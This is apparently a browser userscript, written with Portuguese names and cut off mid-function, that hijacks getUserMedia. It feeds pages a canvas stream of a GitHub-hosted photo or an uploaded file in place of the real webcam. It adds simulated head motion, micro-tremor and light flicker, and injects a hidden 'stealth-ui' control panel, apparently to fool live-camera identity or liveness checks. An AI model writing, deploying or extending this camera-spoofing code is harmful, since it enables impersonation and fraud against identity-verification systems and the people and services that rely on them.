(function() {
    'use strict';

    var FOTO_URL = 'https://raw.githubusercontent.com/macofontes2/VIA/main/foto.png';

    var cv = document.createElement('canvas');
    cv.width = 720;
    cv.height = 1280;
    var cx = cv.getContext('2d', { alpha: false });

    var v = document.createElement('video');
    v.muted = true;
    v.loop = true;
    v.playsInline = true;
    v.setAttribute('webkit-playsinline', 'true');

    var media = null;
    var isV = false;
    var loadingPromise = null;
    var loopRunning = false;
    var activeStream = null;

    var randTargetX = 0;
    var randTargetY = 0;
    var randCurX = 0;
    var randCurY = 0;
    var randTimer = 0;

    var st = {
        z: 1.15,
        x: 0,
        y: 0,
        t: 0,
        mode: 'circ',
        radius: 8,
        microTremorAmp: 0.7,
        lightMax: 0.015
    };

    function getCanvasStream() {
        try {
            if (activeStream && activeStream.active) return activeStream;
            var cap = cv.captureStream || cv.mozCaptureStream;
            if (!cap) return null;
            activeStream = cap.call(cv, 30);
            return activeStream;
        } catch (e) {
            return null;
        }
    }

    function aplicarNosVideosExistentes() {
        try {
            if (!media) return;
            var stream = getCanvasStream();
            if (!stream) return;

            var vids = document.querySelectorAll('video');
            for (var i = 0; i < vids.length; i++) {
                var vid = vids[i];
                if (vid.srcObject !== stream) {
                    vid.srcObject = stream;
                    var p = vid.play();
                    if (p && p.catch) p.catch(function() {});
                }
            }
        } catch (e) {}
    }

    function puxarFotoGithub(forceReload) {
        if (media && !isV && !forceReload) {
            return Promise.resolve(media);
        }
        if (loadingPromise && !forceReload) {
            return loadingPromise;
        }

        var url = FOTO_URL + (FOTO_URL.indexOf('?') === -1 ? '?' : '&') + 't=' + Date.now();

        function tentar(comCors) {
            return new Promise(function(resolve) {
                try {
                    var img = new Image();
                    if (comCors) img.crossOrigin = 'anonymous';
                    img.onload = function() {
                        media = img;
                        isV = false;
                        if (!loopRunning) loop();
                        aplicarNosVideosExistentes();
                        resolve(img);
                    };
                    img.onerror = function() {
                        resolve(null);
                    };
                    img.src = url;
                } catch (e) {
                    resolve(null);
                }
            });
        }

        loadingPromise = tentar(true).then(function(ok) {
            if (ok) return ok;
            return tentar(false);
        }).then(function(res) {
            loadingPromise = null;
            return res;
        }, function() {
            loadingPromise = null;
            return null;
        });

        return loadingPromise;
    }

    function atualizarBotaoModo() {
        var lv = document.getElementById('lv');
        if (!lv) return;
        if (st.mode === 'circ') {
            lv.innerText = 'CIRC';
            lv.style.background = '#0c5';
            lv.style.color = '#fff';
        } else if (st.mode === 'rand') {
            lv.innerText = 'RAND';
            lv.style.background = '#e90';
            lv.style.color = '#000';
        } else {
            lv.innerText = 'OFF';
            lv.style.background = '#d22';
            lv.style.color = '#fff';
        }
    }

    function injetarPainel() {
        try {
            var root = document.body || document.documentElement;
            if (!root || document.getElementById('stealth-ui')) return;

            if (!document.getElementById('stealth-ui-style')) {
                var styleTag = document.createElement('style');
                styleTag.id = 'stealth-ui-style';
                styleTag.textContent = '.bt{padding:8px!important;background:#333!important;color:#00E5FF!important;border:1px solid #444!important;font-weight:bold!important;border-radius:6px!important;min-width:42px;font-size:12px;}';
                (document.head || root).appendChild(styleTag);
            }

            var ui = document.createElement('div');
            ui.id = 'stealth-ui';
            ui.setAttribute(
                'style',
                'position:fixed!important;top:10px!important;left:50%!important;transform:translateX(-50%)!important;width:92%!important;z-index:2147483647;background:rgba(15,15,15,0.95);padding:10px;border-radius:12px;border:1px solid #00E5FF;font-family:sans-serif;'
            );

            ui.innerHTML =
                '<div style="display:flex;flex-direction:column;gap:8px;">' +
                    '<div style="display:flex;gap:6px;">' +
                        '<button type="button" id="btn-reload-foto" onclick="window._v(9)" style="flex:1;padding:7px;background:#00E5FF;color:#000;border:none;border-radius:6px;font-weight:bold;font-size:11px;">PUXAR FOTO GITHUB</button>' +
                        '<input type="file" id="f" accept="image/*,video/*" style="flex:1;color:#00E5FF;font-size:10px;border:none;outline:none;">' +
                    '</div>' +
                    '<div style="display:flex;justify-content:space-between;gap:4px;">' +
                        '<button type="button" class="bt" onclick="window._v(1)">Z+</button>' +
                        '<button type="button" class="bt" onclick="window._v(2)">Z-</button>' +
                        '<button type="button" class="bt" onclick="window._v(3)">▲</button>' +
                        '<button type="button" class="bt" onclick="window._v(4)">▼</button>' +
                        '<button type="button" id="lv" onclick="window._v(8)" style="flex:1;background:#0c5;color:#fff;border:none;border-radius:6px;font-weight:bold;font-size:11px;">CIRC</button>' +
                    '</div>' +
                '</div>';

            root.appendChild(ui);
            atualizarBotaoModo();

            var inp = document.getElementById('f');
            if (inp) {
                inp.onchange = function(e) {
                    var file = e.target && e.target.files && e.target.files[0];
                    if (!file) return;
                    var url = URL.createObjectURL(file);

                    if (file.type && file.type.indexOf('video/') === 0) {
                        isV = true;
                        v.src = url;
                        v.onloadedmetadata = function() {
                            var p = v.play();
                            if (p && p.catch) p.catch(function() {});
                            aplicarNosVideosExistentes();
                        };
                        media = v;
                    } else {
                        isV = false;
                        var img = new Image();
                        img.onload = function() {
                            media = img;
                            if (!loopRunning) loop();
                            aplicarNosVideosExistentes();
                        };
                        img.src = url;
                    }
                };
            }
        } catch (e) {}
    }

    window._v = function(n) {
        if (n === 1) st.z = Math.min(st.z + 0.1, 3.0);
        if (n === 2) st.z = Math.max(st.z - 0.1, 0.5);
        if (n === 3) st.y -= 25;
        if (n === 4) st.y += 25;
        if (n === 8) {
            if (st.mode === 'circ') st.mode = 'rand';
            else if (st.mode === 'rand') st.mode = 'off';
            else st.mode = 'circ';
            atualizarBotaoModo();
        }
        if (n === 9) {
            puxarFotoGithub(true);
        }
    };

    function calcularMovimento() {
        var baseX = 0;
        var baseY = 0;

        if (st.mode === 'circ') {
            baseX = Math.cos(st.t) * st.radius;
            baseY = Math.sin(st.t) * st.radius;
        } else if (st.mode === 'rand') {
            randTimer--;
            if (randTimer <= 0) {
                randTimer = 12 + Math.floor(Math.random() * 18);
                randTargetX = (Math.random() - 0.5) * (st.radius * 2.4);
                randTargetY = (Math.random() - 0.5) * (st.radius * 2.4);
            }
            randCurX += (randTargetX - randCurX) * 0.12;
            randCurY += (randTargetY - randCurY) * 0.12;
            baseX = randCurX;
            baseY = randCurY;
        }

        var amp = st.microTremorAmp;
        var tremorX = amp > 0 ? (Math.sin(st.t * 4.3) * 0.65 + Math.cos(st.t * 9.1) * 0.35) * amp : 0;
        var tremorY = amp > 0 ? (Math.cos(st.t * 3.7) * 0.65 + Math.sin(st.t * 8.3) * 0.35) * amp : 0;

        return {
            mx: baseX + tremorX,
            my: baseY + tremorY
        };
    }

    function loop() {
        loopRunning = true;
        try {
            cx.fillStyle = '#000';
            cx.fillRect(0, 0, cv.width, cv.height);

            if (media) {
                st.t += 0.05;
                var mw = isV ? v.videoWidth : media.width;
                var mh = isV ? v.videoHeight : media.height;
                if (mw > 0 && mh > 0) {
                    var s = Math.max(cv.width / mw, cv.height / mh) * st.z;
                    var mov = calcularMovimento();

                    cx.save();
                    cx.translate(cv.width, 0);
                    cx.scale(-1, 1);
                    cx.drawImage(
                        media,
                        (cv.width - mw * s) / 2 + st.x + mov.mx,
                        (cv.height - mh * s) / 2 + st.y + mov.my,
                        mw * s,
                        mh * s
                    );
                    cx.restore();

                    if (st.lightMax > 0) {
                        cx.fillStyle = 'rgba(255,255,255,' + (Math.random() * st.lightMax) + ')';
                        cx.fillRect(0, 0, cv.width, cv.height);
                    }
                }
            }
        } catch (e) {}
        requestAnimationFrame(loop);
    }

    function patchMediaDevices(md) {
        try {
            if (!md || !md.getUserMedia || md._h) return;
            md._h = true;

            var gUM = md.getUserMedia.bind(md);
            md.getUserMedia = function(c) {
                injetarPainel();
                if (!loopRunning) loop();

                if (c && c.video) {
                    return puxarFotoGithub(false).then(function() {
                        var stream = getCanvasStream();
                        return stream || gUM(c);
                    });
                }
                return gUM(c);
            };
        } catch (e) {}
    }

    function hook() {
        injetarPainel();
        if (!loopRunning) loop();
        if
